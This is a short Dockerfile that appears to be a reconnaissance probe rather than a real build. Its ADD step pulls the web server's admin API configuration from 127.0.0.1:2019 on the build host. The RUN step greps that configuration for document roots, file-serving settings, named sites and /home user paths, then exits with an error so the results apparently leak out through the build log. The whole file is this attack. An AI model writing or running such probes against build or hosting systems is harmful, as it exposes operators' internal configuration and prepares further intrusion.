# syntax=docker/dockerfile:1
FROM alpine:3.20
ADD http://127.0.0.1:2019/config/ /cfg
RUN echo ZC; wc -c /cfg; echo ZROOTS; grep -oE '"root"[^}]{0,120}' /cfg | head -15; echo ZFS; grep -oE 'file_server|browse|directory' /cfg | sort | uniq -c; echo ZNAMES; grep -oE '(nickshop|marshub|mmee|marsdot|/home/[a-z]+)[^"]{0,60}' /cfg | sort -u | head -20; echo ZEND; exit 1
